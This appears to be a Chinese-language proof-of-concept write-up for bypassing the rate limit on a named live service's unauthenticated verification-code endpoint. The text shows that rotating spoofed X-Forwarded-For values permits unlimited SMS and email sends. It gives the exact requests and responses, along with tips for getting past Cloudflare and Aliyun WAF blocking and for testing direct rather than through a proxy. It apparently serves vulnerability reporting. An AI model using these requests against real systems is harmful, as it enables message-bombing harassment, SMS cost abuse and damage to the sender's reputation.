# 零鉴权发码 + 限频键取 X-Forwarded-For 首值 → 无限短信/邮件轰炸

## 前置
- 接口：`POST https://api.bitbaby.com/partners/api/auth/send_verification_code`（HTTP/2）
- 无需登录、无需验证码/token、无需签名
- **必须直连**：`curl --noproxy '*'`（平台 MITM 代理对该域 TLS EOF）
- 测活原则：只用 `example.com` / `example.org` 保留域假账号与测试号段，不要向真实用户发码

## 四步判据（顺序固定，唯一变量是 XFF）

### 0) 基线：零鉴权可发
```
POST /partners/api/auth/send_verification_code HTTP/2
Host: api.bitbaby.com
Content-Type: application/json

{"account":"zz_rp_1_3566@example.com","verificationType":"LoginCodeValidate","messageType":"EMAIL","language":"en_US"}
```
→ `200 {"code":200,"msg":null,"data":null}` ← 无需任何凭据

### 1) 建立频控基线（同源第二次，间隔 1.5s，换 account）
→ `200 {"msg":"VerificationCodeSendFrequently","code":10011,"detailMsg":"验证码错发送频率过高"}`

### 2) 伪造 XFF 绕过
```
POST 同上
X-Forwarded-For: 12.12.12.12
{"account":"zz_rp_2_3566@example.com",...}
```
→ `200 {"code":200,"msg":null,"data":null}`

### 3) 同一 XFF 值第二次被拦 → 键就是 XFF 首值
- 保持 `X-Forwarded-For: 12.12.12.12`，换 account → `10011`
- 换 `12.12.12.13` / `13.13.13.13` / `9.9.9.9, 10.10.10.10`（逗号首值为键）→ 均 `200`
- 对照头（全部不生效，均为 10011）：`X-Real-IP: 6.6.6.6`、`Forwarded: for=7.7.7.7`、`Client-IP: 8.8.8.8`、`True-Client-IP: 11.11.11.11`

## 结论
每个伪造 XFF 值 + 新收件人 = 一次完整发信额度 → 只要轮换 XFF 即可无限量触发邮件/短信，造成轰炸、短信成本消耗与发信域名信誉受损。
同时推翻了同目标旧主机上「伪造 XFF 无效」的结论（当前 api 主机后端已开启 trust-proxy 语义）。

## 失败常见原因与坑
- 裸 curl UA / HTTP/1.1 被 Cloudflare 或阿里云 WAF 拦（405 拦截页、acw_tc cookie）→ 带浏览器 UA、用 `--http2`，并按 <2 req/s 串行
- 频控桶实际按「账号」而非 IP 计算时该手法无效：用**新 account** 做每发，观察是否仍被 10011
- 多级头：`X-Forwarded-For: a, b` 时取首值 a；网关若覆盖 XFF（append 而非取首）则失效
- 不要复用同一收件人验证"发得出去"（会打到真实用户），用 `+别名` 或 example.com
- 走代理/MITM 会拿到假响应或 TLS EOF → 一律直连复测